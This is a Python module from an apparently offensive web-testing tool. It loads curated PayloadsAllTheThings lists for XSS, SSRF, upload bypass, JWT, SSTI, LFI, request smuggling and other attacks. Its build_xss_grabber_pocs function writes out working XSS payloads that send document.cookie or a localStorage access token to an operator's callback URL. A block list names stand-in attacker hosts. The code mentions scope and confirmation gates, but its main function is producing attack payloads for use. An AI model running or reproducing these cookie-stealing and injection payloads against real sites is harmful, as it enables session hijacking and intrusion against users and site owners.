"""N62 + N68 — PayloadsAllTheThings Intruder-lite → probe / attack / modules.

Curated small allowlists from swisskyrepo/PayloadsAllTheThings (MIT).
N62: XSS / SSRF / Upload. N68: JWT, GraphQL, CORS, Deser, SSTI, WebSockets,
Mass Assign, Smuggling, Cache, LFI, OAuth, Proto Pollution.

Rails: SCOPE/CONFIRM/U1/ALWAYS_BLOCK; no Burp; candidate/reflection ≠ Access.
XSS Data Grabber → N36 operator LHOST — never ``attacker.example``.
"""

from __future__ import annotations

import logging
import os
from pathlib import Path
from typing import Any, Mapping, Sequence
from urllib.parse import urlparse

log = logging.getLogger(__name__)

PATT_ATTRIBUTION = (
    "swisskyrepo/PayloadsAllTheThings (MIT) — Intruder-lite curated subset; "
    "https://github.com/swisskyrepo/PayloadsAllTheThings"
)

_REPO_ROOT = Path(__file__).resolve().parent.parent
_PATT_DIR = _REPO_ROOT / "payloads" / "patt"

_LEGACY_EXFIL_HOSTS = frozenset(
    {
        "attacker.example",
        "evil.example",
        "attacker.domain.tld",
        "[attacker.domain.tld]",
    }
)

# Caps — Intruder-lite, not full wordlists.
_XSS_CAP = 48
_SSRF_CAP = 36
_UPLOAD_EXT_CAP = 32
_XSS_ATTACK_DEFAULT_CAP = 8
_CHAPTER_CAP = 32

# N68 chapter file → loader key
_N68_CHAPTERS: dict[str, str] = {
    "jwt": "jwt_secrets_lite.txt",
    "graphql": "graphql_intruder_lite.txt",
    "cors": "cors_origins_lite.txt",
    "deser": "deser_markers_lite.txt",
    "ssti": "ssti_intruder_lite.txt",
    "websocket": "websocket_intruder_lite.txt",
    "mass_assign": "mass_assign_keys_lite.txt",
    "smuggling": "smuggling_probes_lite.txt",
    "cache": "cache_deception_lite.txt",
    "lfi": "lfi_intruder_lite.txt",
    "oauth": "oauth_misconfig_lite.txt",
    "proto": "proto_pollution_lite.txt",
}


def patt_dir() -> Path:
    """Directory holding curated PATT Intruder-lite lists."""
    return _PATT_DIR


def _read_lines(path: Path) -> list[str]:
    if not path.is_file():
        return []
    out: list[str] = []
    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        log.debug("patt list read failed %s: %s", path, exc)
        return []
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        out.append(line)
    return out


def load_chapter(name: str, *, cap: int = _CHAPTER_CAP) -> list[str]:
    """Load one N68 Intruder-lite chapter by key (jwt/graphql/cors/…)."""
    key = (name or "").strip().lower()
    fname = _N68_CHAPTERS.get(key)
    if not fname:
        return []
    lines = _read_lines(_PATT_DIR / fname)
    limit = max(1, int(cap or _CHAPTER_CAP))
    return lines[:limit]


def load_xss_templates(*, cap: int = _XSS_CAP) -> list[str]:
    """Load XSS Intruder-lite templates (may contain ``{MARKER}``)."""
    lines = _read_lines(_PATT_DIR / "xss_intruder_lite.txt")
    limit = max(1, int(cap or _XSS_CAP))
    return lines[:limit]


def load_ssrf_oracles(*, cap: int = _SSRF_CAP) -> list[str]:
    """Load SSRF oracle URLs (IMDS / loopback / file / obfuscation)."""
    lines = _read_lines(_PATT_DIR / "ssrf_intruder_lite.txt")
    limit = max(1, int(cap or _SSRF_CAP))
    return lines[:limit]


def load_upload_extensions(*, cap: int = _UPLOAD_EXT_CAP) -> list[str]:
    """Load upload extension-bypass suffixes (leading ``.``)."""
    lines = _read_lines(_PATT_DIR / "upload_extensions_lite.txt")
    out: list[str] = []
    for line in lines:
        ext = line if line.startswith(".") else f".{line}"
        if ext not in out:
            out.append(ext)
        if len(out) >= max(1, int(cap or _UPLOAD_EXT_CAP)):
            break
    return out


def load_jwt_secrets(*, cap: int = _CHAPTER_CAP) -> list[str]:
    """Weak HMAC secrets for N11 jwt_attack (still ≤10k crack cap elsewhere)."""
    return load_chapter("jwt", cap=cap)


def load_graphql_probes(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("graphql", cap=cap)


def load_cors_origins(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("cors", cap=cap)


def load_deser_markers(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("deser", cap=cap)


def load_ssti_payloads(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("ssti", cap=cap)


def load_websocket_frames(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("websocket", cap=cap)


def load_mass_assign_keys(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("mass_assign", cap=cap)


def load_smuggling_probes(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("smuggling", cap=cap)


def load_cache_paths(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("cache", cap=cap)


def load_lfi_payloads(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("lfi", cap=cap)


def load_oauth_tips(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("oauth", cap=cap)


def load_proto_payloads(*, cap: int = _CHAPTER_CAP) -> list[str]:
    return load_chapter("proto", cap=cap)


def xss_payloads_for_marker(
    marker: str,
    *,
    cap: int | None = None,
    include_base: bool = True,
) -> list[str]:
    """Return XSS payloads with ``{MARKER}`` substituted (deduped, capped)."""
    m = (marker or "BlazarXss").replace('"', "").replace("'", "")[:64] or "BlazarXss"
    limit = max(1, int(cap if cap is not None else _XSS_ATTACK_DEFAULT_CAP))
    out: list[str] = []
    seen: set[str] = set()

    def _add(payload: str) -> None:
        p = (payload or "").strip()
        if not p or p in seen:
            return
        seen.add(p)
        out.append(p)

    if include_base:
        for p in (
            f'<script>document.title="{m}"</script>',
            f'<img src=x onerror=alert("{m}")>',
            f"3'+alert('{m}')+'",
        ):
            _add(p)

    for tmpl in load_xss_templates(cap=_XSS_CAP):
        rendered = (
            tmpl.replace("{MARKER}", m)
            .replace("INJECTX", m)
            .replace("alert(1)", f'alert("{m}")')
            .replace("alert('XSS')", f'alert("{m}")')
        )
        low = rendered.lower()
        if any(h in low for h in _LEGACY_EXFIL_HOSTS):
            continue
        if "attacker." in low and "callback" not in low:
            continue
        _add(rendered)
        if len(out) >= limit:
            break
    return out[:limit]


def ssrf_oracle_urls(
    *,
    cap: int | None = None,
    prefer_first: Sequence[str] | None = None,
) -> list[str]:
    """Deduped SSRF oracle list: preferred first, then PATT Intruder-lite."""
    limit = max(1, int(cap if cap is not None else _SSRF_CAP))
    out: list[str] = []
    seen: set[str] = set()
    for u in list(prefer_first or []) + load_ssrf_oracles(cap=_SSRF_CAP):
        url = (u or "").strip()
        if not url or url in seen:
            continue
        low = url.lower()
        if "burp" in low or "oastify.com" in low or "collaborator" in low:
            continue
        if any(h in low for h in _LEGACY_EXFIL_HOSTS):
            continue
        seen.add(url)
        out.append(url)
        if len(out) >= limit:
            break
    return out


def upload_extension_suffixes(*, cap: int | None = None) -> list[str]:
    """PHP/ASP/SVG extension suffixes for N40 upload fanout."""
    return load_upload_extensions(cap=cap if cap is not None else _UPLOAD_EXT_CAP)


def _callback_host_ok(callback_url: str) -> bool:
    parsed = urlparse((callback_url or "").strip())
    host = (parsed.hostname or "").lower()
    if not host:
        return False
    if host in _LEGACY_EXFIL_HOSTS:
        return False
    if "attacker." in host or host.endswith(".oastify.com"):
        return False
    return True


def build_xss_grabber_pocs(
    callback_url: str,
    *,
    note: str = "",
) -> list[str]:
    """PATT Data Grabber patterns aimed at operator callback (N36 rails)."""
    cb = (callback_url or "").strip()
    if not cb or not _callback_host_ok(cb):
        return []
    sep = "&" if "?" in cb else "?"
    fetch_poc = (
        f'<script>fetch("{cb}{sep}c="+encodeURIComponent(document.cookie))</script>'
    )
    img_poc = (
        f'<script>new Image().src="{cb}{sep}c="+encodeURIComponent(document.cookie)</script>'
    )
    loc_poc = (
        f'<script>document.location="{cb}{sep}c="+encodeURIComponent(document.cookie)</script>'
    )
    storage_poc = (
        f'<script>fetch("{cb}{sep}c="+encodeURIComponent('
        f"localStorage.getItem('access_token')||document.cookie))</script>"
    )
    suffix = f"  <!-- {note} — PATT Data Grabber → N36 -->" if note else (
        "  <!-- PATT Data Grabber → N36 operator LHOST -->"
    )
    return [p + suffix for p in (fetch_poc, img_poc, loc_poc, storage_poc)]


def resolve_grabber_callback(
    environ: Mapping[str, str] | None = None,
) -> str | None:
    """Resolve operator callback URL via N36 rails (or None)."""
    from blazar_core.xss_callback import (
        resolve_xss_callback,
        xss_auto_exfil_enabled,
    )

    env = environ if environ is not None else os.environ
    if not xss_auto_exfil_enabled(env):
        return None
    resolved = resolve_xss_callback(env)
    if not resolved:
        return None
    url = resolved[0]
    return url if _callback_host_ok(url) else None


def primary_xss_grabber_poc(
    *,
    note: str = "",
    environ: Mapping[str, str] | None = None,
) -> str:
    """Primary session-steal PoC: N36 ``build_session_steal_poc`` or legacy copy-paste."""
    from blazar_core.xss_callback import (
        build_session_steal_poc,
        legacy_copy_paste_poc,
        resolve_xss_callback,
        xss_auto_exfil_enabled,
    )

    env = environ if environ is not None else os.environ
    if not xss_auto_exfil_enabled(env):
        return legacy_copy_paste_poc(note=note or "BLAZAR_XSS_AUTO_EXFIL=0")
    resolved = resolve_xss_callback(env)
    if not resolved:
        return legacy_copy_paste_poc(note=note or "no operator callback")
    return build_session_steal_poc(resolved[0], note=note or "PATT grabber→N36")


def n68_chapter_counts() -> dict[str, int]:
    """HUD counters for each N68 chapter (payload counts; never Access)."""
    return {key: len(load_chapter(key)) for key in _N68_CHAPTERS}


def patt_hud_block() -> dict[str, Any]:
    """HUD ``n62`` / ``n68`` counters (payload counts; never Access)."""
    xss_n = len(load_xss_templates())
    ssrf_n = len(load_ssrf_oracles())
    up_n = len(load_upload_extensions())
    chapters = n68_chapter_counts()
    return {
        "patt_intruder_lite": True,
        "patt_deepen_n68": True,
        "attribution": "PayloadsAllTheThings MIT",
        "xss_templates": xss_n,
        "ssrf_oracles": ssrf_n,
        "upload_extensions": up_n,
        "n68_chapters": chapters,
        "n68_chapter_count": len([c for c, n in chapters.items() if n > 0]),
        "grabber_maps_n36": True,
        "candidate_is_access": False,
        "payload_is_access": False,
        "burp": False,
    }


def patt_lists_present() -> bool:
    """True when N62 core + N68 chapter files exist."""
    core = (
        "xss_intruder_lite.txt",
        "ssrf_intruder_lite.txt",
        "upload_extensions_lite.txt",
        "ATTRIBUTION.md",
    )
    if not all((_PATT_DIR / name).is_file() for name in core):
        return False
    return all((_PATT_DIR / fname).is_file() for fname in _N68_CHAPTERS.values())


def patt_n68_lists_present() -> bool:
    """True when all twelve N68 Intruder-lite chapter files exist."""
    return all((_PATT_DIR / fname).is_file() for fname in _N68_CHAPTERS.values())


__all__ = (
    "PATT_ATTRIBUTION",
    "build_xss_grabber_pocs",
    "load_cache_paths",
    "load_chapter",
    "load_cors_origins",
    "load_deser_markers",
    "load_graphql_probes",
    "load_jwt_secrets",
    "load_lfi_payloads",
    "load_mass_assign_keys",
    "load_oauth_tips",
    "load_proto_payloads",
    "load_smuggling_probes",
    "load_ssrf_oracles",
    "load_ssti_payloads",
    "load_upload_extensions",
    "load_websocket_frames",
    "load_xss_templates",
    "n68_chapter_counts",
    "patt_dir",
    "patt_hud_block",
    "patt_lists_present",
    "patt_n68_lists_present",
    "primary_xss_grabber_poc",
    "resolve_grabber_callback",
    "ssrf_oracle_urls",
    "upload_extension_suffixes",
    "xss_payloads_for_marker",
)
